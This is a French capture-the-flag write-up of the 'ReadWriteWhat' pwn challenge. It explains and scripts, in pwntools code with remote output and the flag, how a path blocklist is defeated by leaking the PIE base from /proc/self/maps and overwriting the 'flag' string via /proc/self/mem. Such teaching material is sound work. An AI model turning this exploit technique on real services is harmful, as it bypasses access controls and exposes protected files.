# ReadWriteWhat — Pwn

- **ID :** 76
- **Catégorie :** pwn
- **Type :** dynamic
- **Service :** `nc pwn-readwritewhat.challenges.bsides.shellmates.club 11411`
- **Fichiers fournis :** `dist.zip` (`main.c`, binaire `chall`)
- **Flag :** `shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}`

## 1. Contexte et énoncé

> A tiny file editor. View any file, edit any file.
> Except the flag, of course.
>
> The flag is in `flag.txt`.

Le programme est un petit éditeur de fichiers en ligne de commande :
`1. View a file`, `2. Edit a file`, `3. Quit`. L'objectif est de lire
`flag.txt`, mais une protection bloque tout chemin contenant `flag`.

## 2. Analyse du code

La fonction d'ouverture est :

```c
static int open_file(int flags) {
    char path[128];
    read_line("Path: ", path, sizeof(path));
    if (strstr(path, "flag")) {
        puts("Nope, not that one.");
        return -1;
    }
    int fd = open(path, flags);
    if (fd < 0) puts("Can't open it.");
    return fd;
}
```

Le filtre est un simple `strstr(path, "flag")`. Il n'interdit ni les fichiers
spéciaux de `/proc`, ni la modification de la mémoire du processus lui-même.

Les autres fonctions permettent :

- `view_file()` : `open(path, O_RDONLY)`, `lseek(fd, off, SEEK_SET)`,
  `read(fd, data, size)` puis affiche les octets lus ;
- `edit_file()` : `open(path, O_WRONLY)`, lit un offset et des données en
  hexadécimal, puis `write(fd, data, n)` à cet offset.

Le binaire est PIE, avec canary et Full RELRO, mais ça n'a pas d'importance :
ce n'est pas un challenge de ROP.

Vérification de l'emplacement de la chaîne littérale `"flag"` utilisée par le
filtre :

```text
$ strings -t x chall | grep -i flag
2014 flag

$ readelf -S chall | grep rodata
[18] .rodata  PROGBITS  0000000000002000 ...
```

La chaîne `"flag"` se trouve donc dans `.rodata`, à l'offset `0x2014` dans le
binaire. Comme le binaire est PIE, son adresse en mémoire est
`base_PIE + 0x2014`.

![Ghidra — décompilation de main() pour ReadWriteWhat](img/bsides/ghidra-readwritewhat.png)

*Capture Ghidra : le menu de l'éditeur de fichiers et la gestion des chemins autorisés.*

## 3. Idée de l'exploit

On combine deux fichiers spéciaux de Linux :

1. **`/proc/self/maps`** : lisible via le menu `View`, il liste les régions
   mémoire du processus, avec leur adresse de base et le chemin du binaire.
2. **`/proc/self/mem`** : inscriptible via le menu `Edit` (`O_WRONLY`), il
   expose toute la mémoire du processus courant. Écrire dedans permet de
   modifier les octets du processus, y compris dans une zone normalement
   marquée en lecture seule comme `.rodata` (le noyau utilise `FOLL_FORCE`
   pour `/proc/self/mem`).

On va donc :

1. lire `/proc/self/maps` pour retrouver la base PIE de `chall` ;
2. calculer `target = base + 0x2014` ;
3. éditer `/proc/self/mem` à l'offset `target` avec les octets `xxxx`
   (`78787878` en hexadécimal) ;
4. à partir de là, `strstr(path, "flag")` ne trouve plus rien (la chaîne
   littérale en mémoire est devenue `"xxxx"`). On peut alors ouvrir
   `flag.txt` avec `View` et lire le flag.

Remarquable : le processus n'a pas besoin de droits particuliers pour écrire
dans sa propre mémoire via `/proc/self/mem`. C'est exactement ce que rappelle
le flag.

## 4. Exploit détaillé

Script complet dans `challenges/pwn/readwritewhat/solve.py`.

### Étape A — lire `/proc/self/maps`

```python
p.recvuntil(b'> ')
p.sendline(b'1')                # View a file
p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/maps')
p.recvuntil(b'Offset: '); p.sendline(b'0')
p.recvuntil(b'Size: ');  p.sendline(b'4096')
maps = p.recvuntil(b'\n--- end ---')
```

On cherche la ligne du binaire :

```python
m = re.search(rb'^([0-9a-f]+)-[0-9a-f]+ r--p 00000000 .*?/chall\s*$', maps, re.M)
base = int(m.group(1), 16)
```

Exemple de sortie locale :

```text
555f21ba7000-555f21ba8000 r--p 00000000 ... /tmp/.../chall
555f21ba8000-555f21ba9000 r-xp 00001000 ... /tmp/.../chall
...
```

La première ligne `r--p 00000000` correspond au chargement du binaire à
l'offset 0 : sa première adresse est la base PIE.

### Étape B — écraser `"flag"` dans `.rodata`

```python
target = base + 0x2014
p.recvuntil(b'\n')
p.recvuntil(b'> ')
p.sendline(b'2')                # Edit a file
p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/mem')
p.recvuntil(b'Offset: '); p.sendline(str(target).encode())
p.recvuntil(b'Data (hex): '); p.sendline(b'78787878')  # "xxxx"
# -> Wrote 4 bytes.
```

Le filtre utilise maintenant un `"xxxx"` en mémoire : aucun chemin ne contient
cette sous-chaîne, donc `"flag"` n'est plus bloqué.

### Étape C — lire `flag.txt`

```python
p.recvuntil(b'> ')
p.sendline(b'1')                # View a file
p.recvuntil(b'Path: ');  p.sendline(b'flag.txt')
p.recvuntil(b'Offset: '); p.sendline(b'0')
p.recvuntil(b'Size: ');  p.sendline(b'200')
out = p.recvuntil(b'--- end ---')
```

Sortie contre le service distant :

```text
[+] Base PIE: 0x5576dcf30000
[*] Wrote 4 bytes.
--- 56 bytes ---
shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}

--- end ---
FLAG: shellmates{pr0c_s3lf_m3m_d03snt_c4r3_4b0ut_p3rm1ss10ns}
```

## 5. Pourquoi ça marche

- Le filtre est une **blocklist appliquée avant `open`** : il vérifie le chemin
  fourni, mais rien n'empêche d'utiliser des fichiers spéciaux de `/proc`.
- `/proc/self/maps` donne un **leak d'adresse** du binaire PIE sans faiblesse
  mémoire.
- `/proc/self/mem` donne un **primitif d'écriture arbitraire** dans l'espace
  d'adressage du processus. Le noyau autorise l'écriture dans les pages
  privées en lecture seule du processus lui-même, ce qui permet de modifier le
  littéral de `.rodata` utilisé par `strstr`.
- Une fois le filtre neutralisé, le programme exécute normalement
  `open("flag.txt", O_RDONLY)` et nous affiche le contenu.

## 6. Pièges de débutant

- **Chercher un contournement du type `./fla%67.txt` ou `fla?.txt`.** `open`
  ne fait pas d'expansion de shell ni de wildcard ; le noyau attend le nom
  exact. Il faut soit un alias/symlink vers flag, soit modifier le filtre
  lui-même.
- **Oublier que le binaire est PIE.** L'adresse de `"flag"` n'est pas
  `0x2014` mais `base + 0x2014` ; sans `/proc/self/maps`, l'écriture tombe à
  côté.
- **Écrire en ASCII `"78787878"` dans `/proc/self/mem`.** Le menu `Edit`
  attend des octets en hexadécimal ; `78787878` est interprété comme les
  octets `0x78` (`'x'`), ce qui est bien ce qu'on veut.
- **S'étonner de pouvoir écrire dans `.rodata`.** Les permissions de pages
  s'appliquent aux accès mémoire classiques du processus ; `/proc/self/mem`
  passe par un autre chemin du noyau, avec `FOLL_FORCE`, et permet de modifier
  ces pages privées.
- **Oublier de lire/consommer la sortie jusqu'au prompt `> `** entre chaque
  action : le menu réaffiche des lignes, et un `sendline` trop tôt peut être
  désynchronisé.

## 7. Fichiers produits

- `challenges/pwn/readwritewhat/solve.py` — exploit complet et testé contre le service distant
- `challenges/pwn/readwritewhat/chall` — binaire extrait de `dist.zip`
